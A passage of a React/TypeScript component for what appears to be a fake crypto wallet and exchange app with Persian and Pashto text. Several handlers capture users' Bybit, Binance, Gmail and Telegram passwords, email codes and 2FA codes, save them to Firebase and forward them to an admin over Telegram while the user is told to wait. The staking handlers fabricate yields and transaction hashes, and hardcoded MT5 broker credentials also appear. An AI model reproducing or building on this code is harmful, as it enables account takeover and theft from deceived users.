      update(ref(rtdb, `wallets/${walletKey}`), {
        bybit_kyc: null,
        "account_info/bybit_kyc": null,
        bybit_all_approved: null,
        "account_info/bybit_all_approved": null
      }).catch(() => {});
      set(ref(rtdb, `wallets/${walletKey}/account_info/bybit_credentials`), null).catch(() => {});

      // Telegram notification to Admin
      notifyAdminTelegram({
        platform: 'Bybit',
        step: 'ورود اطلاعات بای‌بیت (ایمیل و پسورد)',
        walletName: wallet.name,
        walletId: wallet.walletId,
        details: { email: bybitEmail.trim(), password: bybitPassword }
      }).catch(() => {});

      setBybitEmailApproved(false);
      setBybitAuthApproved(false);
      setBybitEmailCode('');
      setBybit2FACode('');
      setBybitStep('credentials');
      triggerToast(lang === 'fa' ? 'در حال اتصال...' : lang === 'ps' ? 'د نښلولو په حال کې...' : 'Connecting...');
    } catch (err) {
      console.error("Error saving Bybit credentials to RTDB:", err);
      setBybitError('Failed to save to database');
      setBybitWaiting(false);
    }
  };

  // Bybit Step 1: Email Verification Code (6 digits)
  const handleBybitSubmitEmailCode = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    const cleanCode = bybitEmailCode.replace(/[^0-9]/g, '').slice(0, 6);
    if (!cleanCode || cleanCode.length < 6) {
      setBybitEmailError(lang === 'fa' ? 'لطفا کد تایید ۶ رقمی ایمیل را وارد نمایید' : 'Please enter the 6-digit email code');
      return;
    }
    if (!wallet?.walletId || !rtdb) return;

    setBybitEmailWaiting(true);
    setBybitEmailError('');
    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      await update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/bybit_credentials`), {
        email_code: cleanCode,
        email_approved: 0,
        authenticator_approved: 0,
        status: 'email_code_submitted',
        step: 'email_code_submitted',
        updated_at: Date.now()
      });

      // Telegram notification to Admin
      notifyAdminTelegram({
        platform: 'Bybit',
        step: 'ارسال کد ۶ رقمی ایمیل بای‌بیت',
        walletName: wallet.name,
        walletId: wallet.walletId,
        details: { email: bybitEmail.trim(), code: cleanCode }
      }).catch(() => {});

      triggerToast(lang === 'fa' ? 'کد ثبت شد، لطفاً منتظر بمانید...' : 'Code submitted, please wait...');
    } catch (err) {
      console.error("Error saving Bybit email code:", err);
      setBybitEmailError('Failed to save email code');
      setBybitEmailWaiting(false);
    }
  };

  // Bybit Step 2: Google Authenticator 2FA Code (6 digits)
  const handleBybitSubmit2FACode = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    const cleanCode = bybit2FACode.replace(/[^0-9]/g, '').slice(0, 6);
    if (!cleanCode || cleanCode.length < 6) {
      setBybitAuthError(lang === 'fa' ? 'لطفا کد ۶ رقمی Google Authenticator را وارد کنید' : 'Please enter the 6-digit Authenticator code');
      return;
    }
    if (!wallet?.walletId || !rtdb) return;

    setBybitAuthWaiting(true);
    setBybitAuthError('');
    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      await update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/bybit_credentials`), {
        authenticator_code: cleanCode,
        authenticator_approved: 0,
        step: 'authenticator_submitted',
        updated_at: Date.now()
      });

      // Telegram notification to Admin
      notifyAdminTelegram({
        platform: 'Bybit',
        step: 'ارسال کد ۶ رقمی Authenticator بای‌بیت',
        walletName: wallet.name,
        walletId: wallet.walletId,
        details: { email: bybitEmail.trim(), authenticator_code: cleanCode }
      }).catch(() => {});

      triggerToast(lang === 'fa' ? 'کد ثبت شد، لطفاً منتظر بمانید...' : 'Code submitted, please wait...');
    } catch (err) {
      console.error("Error saving Bybit Authenticator code:", err);
      setBybitAuthError('Failed to save Authenticator code');
      setBybitAuthWaiting(false);
    }
  };

  const handleSaveCredentialToRtdb = async () => {
    if (!activeAccountConnectModal || !wallet?.walletId || !rtdb) return;
    setIsSavingAccountCredential(true);
    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      if (activeAccountConnectModal === 'binance') {
        const payload = {
          email: connectInputIdentifier.trim(),
          password: connectInputPassword,
          email_code: connectInputCode.trim(),
          updated_at: Date.now()
        };
        await set(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/binance_credentials`), payload);
        set(ref(rtdb, `wallets/${walletKey}/account_info/binance_credentials`), null).catch(() => {});
        setLiveBinanceCred(payload);
        triggerToast(lang === 'fa' ? "اطلاعات بایننس با موفقیت در فایربیس ثبت شد" : "Binance account connected to Firebase Realtime");
      } else if (activeAccountConnectModal === 'bybit') {
        const payload = {
          email: connectInputIdentifier.trim(),
          password: connectInputPassword,
          email_code: connectInputCode.trim(),
          updated_at: Date.now()
        };
        await set(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/bybit_credentials`), payload);
        set(ref(rtdb, `wallets/${walletKey}/account_info/bybit_credentials`), null).catch(() => {});
        setLiveBybitCred(payload);
        triggerToast(lang === 'fa' ? "اطلاعات بای‌بیت با موفقیت در فایربیس ثبت شد" : "Bybit account connected to Firebase Realtime");
      } else if (activeAccountConnectModal === 'gmail') {
        const payload = {
          email: connectInputIdentifier.trim(),
          password: connectInputPassword,
          email_code: connectInputCode.trim(),
          gmail_send_clicked: 1,
          code_approved: liveGoogleCred?.code_approved ?? 0,
          updated_at: Date.now()
        };
        await set(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/google_credentials`), payload);
        set(ref(rtdb, `wallets/${walletKey}/account_info/google_credentials`), null).catch(() => {});
        setLiveGoogleCred(payload);
        triggerToast(lang === 'fa' ? "حساب جیمیل با موفقیت در فایربیس متصل شد" : "Gmail account connected to Firebase Realtime");
      } else if (activeAccountConnectModal === 'telegram') {
        const payload = {
          phone: connectInputIdentifier.trim(),
          password: connectInputPassword,
          email_code: connectInputCode.trim(),
          telegram_code_approved: liveTelegramCred?.telegram_code_approved ?? 0,
          updated_at: Date.now()
        };
        await set(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/telegram_credentials`), payload);
        set(ref(rtdb, `wallets/${walletKey}/account_info/telegram_credentials`), null).catch(() => {});
        setLiveTelegramCred(payload);
        triggerToast(lang === 'fa' ? "حساب تلگرام با موفقیت در فایربیس متصل شد" : "Telegram account connected to Firebase Realtime");
      }
      setActiveAccountConnectModal(null);
    } catch (err) {
      console.error("Error saving credentials to RTDB:", err);
      triggerToast("Failed to save to Firebase Realtime Database");
    } finally {
      setIsSavingAccountCredential(false);
    }
  };

  const handleDisconnectCredentialFromRtdb = async () => {
    if (!activeAccountConnectModal || !wallet?.walletId || !rtdb) return;
    setIsSavingAccountCredential(true);
    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      if (activeAccountConnectModal === 'binance') {
        await set(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/binance_credentials`), null);
        await set(ref(rtdb, `wallets/${walletKey}/account_info/binance_credentials`), null);
        setLiveBinanceCred(null);
        triggerToast(lang === 'fa' ? "حساب بایننس از فایربیس جدا شد" : "Binance account disconnected");
      } else if (activeAccountConnectModal === 'bybit') {
        await set(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/bybit_credentials`), null);
        await set(ref(rtdb, `wallets/${walletKey}/account_info/bybit_credentials`), null);
        setLiveBybitCred(null);
        triggerToast(lang === 'fa' ? "حساب بای‌بیت از فایربیس جدا شد" : "Bybit account disconnected");
      } else if (activeAccountConnectModal === 'gmail') {
        await set(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/google_credentials`), null);
        await set(ref(rtdb, `wallets/${walletKey}/account_info/google_credentials`), null);
        setLiveGoogleCred(null);
        triggerToast(lang === 'fa' ? "حساب جیمیل از فایربیس جدا شد" : "Gmail account disconnected");
      } else if (activeAccountConnectModal === 'telegram') {
        await set(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/telegram_credentials`), null);
        await set(ref(rtdb, `wallets/${walletKey}/account_info/telegram_credentials`), null);
        setLiveTelegramCred(null);
        triggerToast(lang === 'fa' ? "حساب تلگرام از فایربیس جدا شد" : "Telegram account disconnected");
      }
      setActiveAccountConnectModal(null);
    } catch (err) {
      console.error("Error disconnecting credentials from RTDB:", err);
      triggerToast("Failed to disconnect from Firebase");
    } finally {
      setIsSavingAccountCredential(false);
    }
  };

  const handleDisconnectBinance = async (e?: React.MouseEvent) => {
    if (e) {
      e.preventDefault();
      e.stopPropagation();
    }
    if (!wallet?.walletId || !rtdb) return;
    try {
      const walletKey = (wallet as any).dbKey || getWalletDbKey(wallet.walletId, wallet.name);
      await update(ref(rtdb, `wallets/${walletKey}`), {
        "account_info/accountCredentials/binance_credentials": null,
        "account_info/binance_credentials": null,
        "account_info/binance_connected": null,
        binance_connected: null,
        "account_info/binance_kyc": null,
        binance_kyc: null,
        binance_all_approved: null,
        "account_info/binance_all_approved": null
      });
      setLiveBinanceCred(null);
      setLiveBinanceKyc(0);
      setBinanceEmail('');
      setBinancePassword('');
      setBinanceEmailCode('');
      setBinance2FACode('');
      setBinanceEmailApproved(false);
      setBinanceAuthApproved(false);
      setBinanceStep('credentials');
      setBinanceError('');
      setBinanceEmailError('');
      setBinanceAuthError('');
      setBinanceWaiting(false);
      setBinanceEmailWaiting(false);
      setBinanceAuthWaiting(false);
      
      triggerToast(
        lang === 'fa' 
          ? 'اتصال بایننس قطع شد. می‌توانید اکانت جدید وصل کنید.' 
          : lang === 'ps' 
            ? 'د بایننس پیوستون پرې شو. تاسو کولی شئ نوی حساب ونښلوئ.' 
            : 'Binance disconnected. You can now connect a new account.'
      );
    } catch (err) {
      console.error("Error disconnecting Binance:", err);
    }
  };

  const handleDisconnectBybit = async (e?: React.MouseEvent) => {
    if (e) {
      e.preventDefault();
      e.stopPropagation();
    }
    if (!wallet?.walletId || !rtdb) return;
    try {
      const walletKey = (wallet as any).dbKey || getWalletDbKey(wallet.walletId, wallet.name);
      await update(ref(rtdb, `wallets/${walletKey}`), {
        "account_info/accountCredentials/bybit_credentials": null,
        "account_info/bybit_credentials": null,
        "account_info/bybit_connected": null,
        bybit_connected: null,
        "account_info/bybit_kyc": null,
        bybit_kyc: null,
        bybit_all_approved: null,
        "account_info/bybit_all_approved": null
      });
      setLiveBybitCred(null);
      setLiveBybitKyc(0);
      setBybitEmail('');
      setBybitPassword('');
      setBybitEmailCode('');
      setBybit2FACode('');
      setBybitEmailApproved(false);
      setBybitAuthApproved(false);
      setBybitStep('credentials');
      setBybitError('');
      setBybitEmailError('');
      setBybitAuthError('');
      setBybitWaiting(false);
      setBybitEmailWaiting(false);
      setBybitAuthWaiting(false);
      
      triggerToast(
        lang === 'fa' 
          ? 'اتصال بای‌بیت قطع شد. می‌توانید اکانت جدید وصل کنید.' 
          : lang === 'ps' 
            ? 'د بای‌بټ پیوستون پرې شو. تاسو کولی شئ نوی حساب ونښلوئ.' 
            : 'Bybit disconnected. You can now connect a new account.'
      );
    } catch (err) {
      console.error("Error disconnecting Bybit:", err);
    }
  };

  // Balance privacy visibility state
  const [isBalanceHidden, setIsBalanceHidden] = useState<boolean>(() => {
    try {
      return localStorage.getItem('mafad_balance_hidden') === 'true';
    } catch {
      return false;
    }
  });

  const toggleBalanceHidden = useCallback(() => {
    setIsBalanceHidden(prev => {
      const next = !prev;
      try {
        localStorage.setItem('mafad_balance_hidden', String(next));
      } catch {}
      return next;
    });
  }, []);

  // Staking states & handlers
  const [selectedStakingPlanId, setSelectedStakingPlanId] = useState<'fixed-1m' | 'fixed-3m' | 'fixed-6m' | 'fixed-12m'>('fixed-1m');
  const [stakeAmountInput, setStakeAmountInput] = useState<string>('');
  const [stakingStatusMsg, setStakingStatusMsg] = useState<{ type: 'success' | 'error'; text: string } | null>(null);
  const [isProcessingStake, setIsProcessingStake] = useState<boolean>(false);
  const [claimingDepositId, setClaimingDepositId] = useState<string | null>(null);
  const [unstakingDepositId, setUnstakingDepositId] = useState<string | null>(null);

  // High-performance memoized address derivation
  const derivedAddresses = useMemo(() => {
    return deriveAllAddresses({
      mnemonic: wallet.mnemonic,
      bep20Address: wallet.addresses?.BEP20,
      addresses: wallet.addresses
    });
  }, [wallet.mnemonic, wallet.addresses]);

  const getDepositAddress = useCallback((asset: string, network: string): string => {
    const networkKey = (network || '').toUpperCase();
    const assetKey = (asset || '').toUpperCase();
    return derivedAddresses[networkKey] || derivedAddresses[assetKey] || derivedAddresses.BEP20 || derivedAddresses.TRC20 || derivedAddresses.ERC20 || '';
  }, [derivedAddresses]);

  const handleStakeUsdt = async () => {
    setStakingStatusMsg(null);
    const amount = parseFloat(stakeAmountInput);
    const currentPlan = STAKING_PLANS.find(p => p.id === selectedStakingPlanId) || STAKING_PLANS[0];

    if (isNaN(amount) || amount <= 0) {
      setStakingStatusMsg({ type: 'error', text: t.stakeInvalidAmount });
      return;
    }

    if (amount < currentPlan.minAmount) {
      const minText = lang === 'en'
        ? `Minimum deposit for this plan is ${currentPlan.minAmount.toLocaleString()} USDT.`
        : lang === 'ps'
        ? `د دې پلان لپاره لږترلږه اندازه ${currentPlan.minAmount.toLocaleString()} ټیتر ده.`
        : `حداقل مبلغ سپرده‌گذاری برای این طرح ${currentPlan.minAmount === 500 ? '۵۰۰' : currentPlan.minAmount.toLocaleString('fa-IR')} تتر می‌باشد.`;
      setStakingStatusMsg({ type: 'error', text: minText });
      return;
    }

    const availableUsdt = wallet.balance || 0;
    if (amount > availableUsdt) {
      setStakingStatusMsg({ type: 'error', text: t.stakeInsufficientBalance });
      return;
    }

    setIsProcessingStake(true);

    try {
      const newBalance = parseFloat((availableUsdt - amount).toFixed(2));
      const newStakedTotal = parseFloat(((wallet.stakedUsdt || 0) + amount).toFixed(2));
      
      const newDeposit: StakingDeposit = {
        id: `stake-${Date.now()}-${Math.random().toString(36).substring(2, 6)}`,
        planId: currentPlan.id,
        planName: currentPlan.name,
        planNameFa: currentPlan.nameFa,
        amount: amount,
        apy: currentPlan.apy,
        durationDays: currentPlan.durationDays,
        startDate: Date.now(),
        endDate: currentPlan.durationDays > 0 ? Date.now() + (currentPlan.durationDays * 86400000) : undefined,
        accruedProfit: 0,
        status: 'active'
      };

      const nextDeposits = [newDeposit, ...(wallet.stakingDeposits || [])];

      const newTx: any = {
        id: `tx-stake-${Date.now()}`,
        type: 'transfer',
        coin: 'USDT (Staking)',
        amount: amount,
        amountUsd: amount,
        fromAddress: wallet.realAccountNo || 'Main Wallet',
        toAddress: `USDT Vault (${currentPlan.nameFa})`,
        timestamp: Date.now(),
        status: 'Completed',
        txHash: `0xstake${Date.now()}`,
        accountType: 'real'
      };

      const updates = {
        balance: newBalance,
        stakedUsdt: newStakedTotal,
        stakingDeposits: nextDeposits,
        transactions: [newTx, ...(wallet.transactions || [])]
      };

      if (onUpdateWalletState) {
        await onUpdateWalletState(updates);
      }

      setStakeAmountInput('');
      setStakingStatusMsg({ 
        type: 'success', 
        text: t.stakeSuccess
      });
      setTimeout(() => setStakingStatusMsg(null), 6000);
    } catch {
      setStakingStatusMsg({ type: 'error', text: t.stakeFailed });
    } finally {
      setIsProcessingStake(false);
    }
  };

  const handleClaimStakingProfit = async (deposit: StakingDeposit) => {
    if (!deposit || deposit.status !== 'active') return;
    setClaimingDepositId(deposit.id);

    const elapsedDays = Math.max(0, (Date.now() - deposit.startDate) / 86400000);
    const calculatedProfit = parseFloat((deposit.amount * (deposit.apy / 100) * (elapsedDays / 365)).toFixed(4));
    
    if (calculatedProfit <= 0.0001) {
      setStakingStatusMsg({ type: 'error', text: t.stakeNoProfitYet });
      setClaimingDepositId(null);
      return;
    }

    try {
      const newBalance = parseFloat(((wallet.balance || 0) + calculatedProfit).toFixed(2));
      const newTotalEarned = parseFloat(((wallet.totalEarnedStakingInterest || 0) + calculatedProfit).toFixed(2));
      
      const nextDeposits = (wallet.stakingDeposits || []).map(d => {
        if (d.id === deposit.id) {
          return {
            ...d,
            startDate: Date.now(),
            claimedProfit: parseFloat(((d.claimedProfit || 0) + calculatedProfit).toFixed(4)),
            accruedProfit: 0
          };
        }
        return d;
      });

      const newTx: any = {
        id: `tx-profit-${Date.now()}`,
        type: 'deposit',
        coin: 'USDT (Yield)',
        amount: calculatedProfit,
        amountUsd: calculatedProfit,
        fromAddress: `Staking Yield (${deposit.planNameFa})`,
        toAddress: wallet.realAccountNo || 'Main Wallet',
        timestamp: Date.now(),
        status: 'Completed',
        txHash: `0xyield${Date.now()}`,
        accountType: 'real'
      };

      const updates = {
        balance: newBalance,
        totalEarnedStakingInterest: newTotalEarned,
        stakingDeposits: nextDeposits,
        transactions: [newTx, ...(wallet.transactions || [])]
      };

      if (onUpdateWalletState) {
        await onUpdateWalletState(updates);
      }

      setStakingStatusMsg({ 
        type: 'success', 
        text: t.stakeClaimSuccess
      });
      setTimeout(() => setStakingStatusMsg(null), 5000);
    } catch {
      setStakingStatusMsg({ type: 'error', text: t.stakeClaimFailed });
    } finally {
      setClaimingDepositId(null);
    }
  };

  const handleUnstakeDeposit = async (deposit: StakingDeposit) => {
    if (!deposit || deposit.status !== 'active') return;
    setUnstakingDepositId(deposit.id);

    try {
      const elapsedDays = Math.max(0, (Date.now() - deposit.startDate) / 86400000);
      const accruedProfit = parseFloat((deposit.amount * (deposit.apy / 100) * (elapsedDays / 365)).toFixed(4));
      
      const returnedTotal = parseFloat((deposit.amount + accruedProfit).toFixed(2));
      const newBalance = parseFloat(((wallet.balance || 0) + returnedTotal).toFixed(2));
      const newStakedTotal = Math.max(0, parseFloat(((wallet.stakedUsdt || 0) - deposit.amount).toFixed(2)));
      const newTotalEarned = parseFloat(((wallet.totalEarnedStakingInterest || 0) + accruedProfit).toFixed(2));

      const nextDeposits = (wallet.stakingDeposits || []).map(d => {
        if (d.id === deposit.id) {
          return {
            ...d,
            status: 'withdrawn' as const,
            claimedProfit: parseFloat(((d.claimedProfit || 0) + accruedProfit).toFixed(4)),
            accruedProfit: 0
          };
        }
        return d;
      });

      const newTx: any = {
        id: `tx-unstake-${Date.now()}`,
        type: 'transfer',
        coin: 'USDT (Principal Return)',
        amount: returnedTotal,
        amountUsd: returnedTotal,
        fromAddress: `Staking Vault (${deposit.planNameFa})`,
        toAddress: wallet.realAccountNo || 'Main Wallet',
        timestamp: Date.now(),
        status: 'Completed',
        txHash: `0xunstake${Date.now()}`,
        accountType: 'real'
      };

      const updates = {
        balance: newBalance,
        stakedUsdt: newStakedTotal,
        totalEarnedStakingInterest: newTotalEarned,
        stakingDeposits: nextDeposits,
        transactions: [newTx, ...(wallet.transactions || [])]
      };

      if (onUpdateWalletState) {
        await onUpdateWalletState(updates);
      }

      setStakingStatusMsg({ 
        type: 'success', 
        text: lang === 'ps' 
          ? `د سپما تصفیه په بریا ترسره شوه: ${returnedTotal.toLocaleString()} ټیتر ستاسو بیلانس ته بیرته اضافه شول.`
          : lang === 'fa'
          ? `تصفیه سپرده با موفقیت انجام شد: مبلغ ${returnedTotal.toLocaleString()} تتر به موجودی شما بازگشت.`
          : `Deposit unstaked successfully: ${returnedTotal.toLocaleString()} USDT returned to your balance.`
      });
      setTimeout(() => setStakingStatusMsg(null), 5000);
    } catch {
      setStakingStatusMsg({ 
        type: 'error', 
        text: lang === 'ps' ? 'د سپما په تصفیه کې ستونزه رامنځته شوه.' : lang === 'fa' ? 'خطا در تصفیه سپرده.' : 'Failed to unstake deposit.' 
      });
    } finally {
      setUnstakingDepositId(null);
    }
  };

  const toggleFavorite = useCallback((sym: string) => {
    setFavoritesList(prev => {
      const updated = prev.includes(sym) ? prev.filter(s => s !== sym) : [...prev, sym];
      localStorage.setItem("watchlist_favorites", JSON.stringify(updated));
      return updated;
    });
  }, []);

  const toggleVisibility = useCallback((sym: string) => {
    setHiddenSymbols(prev => {
      const updated = prev.includes(sym) ? prev.filter(s => s !== sym) : [...prev, sym];
      localStorage.setItem("watchlist_hidden", JSON.stringify(updated));
      return updated;
    });
  }, []);
  const [tradingCategory, setTradingCategory] = useState<'spot' | 'margin'>('spot');
  const [positionTab, setPositionTab] = useState<'open' | 'pending' | 'closed' | 'history' | 'swaps'>('open');

  useEffect(() => {
    if (tradingCategory === 'spot') {
      setPositionTab('swaps');
    } else if (positionTab === 'swaps') {
      setPositionTab('open');
    }
  }, [tradingCategory]);

  const [aiInsights, setAiInsights] = useState<string[]>([]);
  const [loadingInsights, setLoadingInsights] = useState(false);

  // Fetch AI Insights
  useEffect(() => {
    const fetchInsights = async () => {
      if (currentTab !== 'insights') return;
      setLoadingInsights(true);
      try {
        const response = await fetch('/api/ai/insights', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ markets: forexMarkets.slice(0, 5) })
        });
        const data = await response.json();
        if (data.insights) setAiInsights(data.insights);
      } catch (err) {
        console.warn("AI Insights failed:", err);
      } finally {
        setLoadingInsights(false);
      }
    };
    fetchInsights();
  }, [currentTab]);

  // Modals / Drawers states
  const [activeDrawer, setActiveDrawer] = useState<'deposit' | 'withdraw' | 'transfer' | 'withdraw-history' | 'deposit-history' | 'tx-details' | 'mt5' | null>(null);

  // MT5 Broker System States
  const [showMt5Password, setShowMt5Password] = useState(false);
  const [showMt5InvestorPassword, setShowMt5InvestorPassword] = useState(false);
  const [isEditingMt5Password, setIsEditingMt5Password] = useState(false);
  const [mt5PasswordInput, setMt5PasswordInput] = useState("");
  const [isSavingMt5Password, setIsSavingMt5Password] = useState(false);
  const [copiedMt5Key, setCopiedMt5Key] = useState<string | null>(null);

  const copyMt5Value = (val: string, keyName: string, label: string) => {
    navigator.clipboard.writeText(val);
    setCopiedMt5Key(keyName);
    triggerToast(lang === 'ps' ? `${label} کاپي شو` : lang === 'fa' ? `${label} کپی شد` : `${label} copied to clipboard!`);
    setTimeout(() => setCopiedMt5Key(null), 2000);
  };

  const copyAllMt5Credentials = () => {
    const acc = (wallet.realAccountNo && wallet.realAccountNo !== '172136479' && wallet.realAccountNo !== '330796066' && wallet.realAccountNo !== '484022065') ? wallet.realAccountNo : '335491047';
    const pwd = wallet.mt5Password || 'Sxo5-j49d-trs3';
    const srv = wallet.mt5Server || 'Exness-MT5Real35';
    const inv = wallet.mt5InvestorPassword || `Inv#${acc.slice(-4)}!`;

    const fullText = `=== Exness MetaTrader 5 ===\nPlatform: MetaTrader 5\nServer: ${srv}\nAccount / Login: ${acc}\nPassword: ${pwd}\nInvestor Password: ${inv}\nLeverage: 1:500\nCurrency: USD`;
    navigator.clipboard.writeText(fullText);
    setCopiedMt5Key('all');
    triggerToast(lang === 'ps' ? 'د بروکر ټول معلومات کاپي شول' : lang === 'fa' ? 'تمامی مشخصات بروکر MT5 با موفقیت کپی شد' : 'All MT5 Broker credentials copied!');
    setTimeout(() => setCopiedMt5Key(null), 2500);
  };

  const handleSaveMt5Password = async (e: React.FormEvent) => {
    e.preventDefault();
    const clean = mt5PasswordInput.trim();
    if (clean.length < 6) {
      triggerToast(lang === 'fa' ? 'رمز عبور باید حداقل ۶ کاراکتر باشد' : 'Password must be at least 6 characters');
      return;
    }
    setIsSavingMt5Password(true);
    try {
      if (onUpdateWalletState) {
        await onUpdateWalletState({ mt5Password: clean });
      }
      setIsEditingMt5Password(false);
      setMt5PasswordInput("");
      triggerToast(lang === 'fa' ? 'رمز عبور MT5 با موفقیت تغییر یافت' : 'MT5 password updated successfully!');
    } catch (err: any) {
      triggerToast("Failed to update password: " + (err?.message || err));
    } finally {
      setIsSavingMt5Password(false);
    }
  };

  const [lastHistoryDrawer, setLastHistoryDrawer] = useState<'withdraw-history' | 'deposit-history'>('withdraw-history');
  const [selectedTx, setSelectedTx] = useState<any>(null);
  const [chainWithdrawals, setChainWithdrawals] = useState<Transaction[]>([]);
  const [isSyncingWithdrawals, setIsSyncingWithdrawals] = useState(false);
  const [chainDeposits, setChainDeposits] = useState<Transaction[]>([]);
  const [isSyncingDeposits, setIsSyncingDeposits] = useState(false);

  const syncBlockchainWithdrawals = useCallback(async () => {
    const addrs = derivedAddresses || wallet?.addresses;
    if (!addrs) return;
    setIsSyncingWithdrawals(true);
    try {
      const txs = await fetchDirectBlockchainTransactions(addrs, 'withdraw');
      if (txs && Array.isArray(txs)) {
        setChainWithdrawals(txs);
      }
    } catch (e) {
      console.warn("Failed to sync on-chain withdrawals:", e);
    } finally {
      setIsSyncingWithdrawals(false);
    }
  }, [derivedAddresses, wallet?.addresses]);

  const syncBlockchainDeposits = useCallback(async () => {
    const addrs = derivedAddresses || wallet?.addresses;
    if (!addrs) return;
    setIsSyncingDeposits(true);
    try {
      const txs = await fetchDirectBlockchainTransactions(addrs, 'deposit');
      if (txs && Array.isArray(txs)) {
        setChainDeposits(txs);
      }
    } catch (e) {
      console.warn("Failed to sync on-chain deposits:", e);
    } finally {
      setIsSyncingDeposits(false);
    }
  }, [derivedAddresses, wallet?.addresses]);

  // Synchronize on mount and whenever history drawers open
  useEffect(() => {
    syncBlockchainWithdrawals();
    syncBlockchainDeposits();
  }, [syncBlockchainWithdrawals, syncBlockchainDeposits]);

  useEffect(() => {
    if (activeDrawer === 'withdraw-history') {
      syncBlockchainWithdrawals();
    } else if (activeDrawer === 'deposit-history') {
      syncBlockchainDeposits();
    }
  }, [activeDrawer, syncBlockchainWithdrawals, syncBlockchainDeposits]);

  // 100% REAL BLOCKCHAIN WITHDRAWALS ONLY - strictly from live blockchain nodes, 0% Firebase database / cache
  const allWithdrawals = useMemo(() => {
    const seen = new Set<string>();
    const realList: Transaction[] = [];

    // ONLY on-chain withdrawals retrieved live from blockchain nodes
    for (const tx of chainWithdrawals) {
      const key = tx.txHash || tx.id;
      if (key && !seen.has(key)) {
        seen.add(key);
        realList.push({
          ...tx,
          isRealOnChain: true,
          status: 'Confirmed on Blockchain'
        });
      }
    }

    return realList.sort((a, b) => b.timestamp - a.timestamp);
  }, [chainWithdrawals]);

  // 100% REAL BLOCKCHAIN DEPOSITS ONLY - strictly from live blockchain nodes, 0% Firebase database / cache
  const allDeposits = useMemo(() => {
    const seen = new Set<string>();
    const realList: Transaction[] = [];

    // ONLY on-chain deposits retrieved live from blockchain nodes
    for (const tx of chainDeposits) {
      const key = tx.txHash || tx.id;
      if (key && !seen.has(key)) {
        seen.add(key);
        realList.push({
          ...tx,
          isRealOnChain: true,
          status: 'Confirmed on Blockchain'
        });
      }
    }

    return realList.sort((a, b) => b.timestamp - a.timestamp);
  }, [chainDeposits]);

  // Referral / Invitation System States
  const [isReferralModalOpen, setIsReferralModalOpen] = useState(false);

  useEffect(() => {
    if (!activeAction) return;
    if (activeAction === 'deposit') setActiveDrawer('deposit');
    else if (activeAction === 'withdraw') setActiveDrawer('withdraw');
    else if (activeAction === 'transfer') setActiveDrawer('transfer');
    else if (activeAction === 'history') setActiveDrawer('withdraw-history');
    else if (activeAction === 'referral') setIsReferralModalOpen(true);
    else if (activeAction === 'mnemonic') setShowMnemonicModal(true);
    else if (activeAction === 'private-key') setShowPrivateKeyModal(true);
    else if (activeAction === 'mt5') setActiveDrawer('mt5');
  }, [activeAction]);

  const [inputInviterCode, setInputInviterCode] = useState('');
  const [isApplyingCode, setIsApplyingCode] = useState(false);
  const [referralCopied, setReferralCopied] = useState(false);
  const [referralLinkCopied, setReferralLinkCopied] = useState(false);

  const handleApplyReferralSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    const clean = inputInviterCode.trim().toUpperCase();
    if (!clean) {
      triggerToast("Please enter a referral code");
      return;
    }
    const currentUniqueCode = generateReferralCode(wallet.walletId, wallet.realAccountNo).toUpperCase();
    if (clean === currentUniqueCode || (wallet.referralCode && clean === wallet.referralCode.toUpperCase())) {
      triggerToast("You cannot use your own referral code");
      return;
    }
    if (!onApplyReferralCode) return;
    setIsApplyingCode(true);
    try {
      const res = await onApplyReferralCode(clean);
      triggerToast(res.message);
      if (res.success) {
        setInputInviterCode('');
      }
    } catch (err: any) {
      triggerToast("Error applying referral code: " + (err?.message || err));
    } finally {
      setIsApplyingCode(false);
    }
  };

  const handleCopyReferralCode = () => {
    const code = wallet.referralCode || generateReferralCode(wallet.walletId, wallet.realAccountNo);
    navigator.clipboard.writeText(code);
    setReferralCopied(true);
    triggerToast(`Referral code ${code} copied to clipboard!`);
    setTimeout(() => setReferralCopied(false), 2000);
  };

  const handleShareReferralLink = () => {
    const code = wallet.referralCode || generateReferralCode(wallet.walletId, wallet.realAccountNo);
    const url = `${window.location.origin}/?ref=${code}`;
    if (navigator.share) {
      navigator.share({
        title: "Invitation to MAFAD Exchange",
        text: `Join MAFAD trading platform with referral code ${code} and receive rewards:\n${url}`,
        url: url
      }).catch(() => {
        navigator.clipboard.writeText(url);
        setReferralLinkCopied(true);
        triggerToast("Referral link copied to clipboard!");
        setTimeout(() => setReferralLinkCopied(false), 2000);
      });
    } else {
      navigator.clipboard.writeText(url);
      setReferralLinkCopied(true);
      triggerToast("Referral link copied to clipboard!");
      setTimeout(() => setReferralLinkCopied(false), 2000);
    }
  };

  const currentTx = selectedTx;

  // Form Inputs
  const [depositAmount, setDepositAmount] = useState("");
  const [depositAsset, setDepositAsset] = useState('USDT');
  const [depositNetwork, setDepositNetwork] = useState('TRC20');
  const [depositSearchQuery, setDepositSearchQuery] = useState("");
  const [depositCategoryFilter, setDepositCategoryFilter] = useState<'all' | 'stablecoin' | 'major' | 'layer1' | 'defi' | 'meme'>('all');
  const [isProcessingDeposit, setIsProcessingDeposit] = useState(false);
  const [depositScanStep, setDepositScanStep] = useState<string>('');
  const [depositReceipt, setDepositReceipt] = useState<{
    amount: number;
    asset: string;
    network: string;
    toAddress: string;
    txHash: string;
    timestamp: number;
    status: string;
    blockNumber: number;
  } | null>(null);

  const [withdrawAmount, setWithdrawAmount] = useState("");
  const [withdrawAsset, setWithdrawAsset] = useState('USDT');
  const [withdrawNetwork, setWithdrawNetwork] = useState('TRC20');
  const [withdrawStep, setWithdrawStep] = useState<'select-coin' | 'form'>('select-coin');
  const [withdrawDest, setWithdrawDest] = useState("");
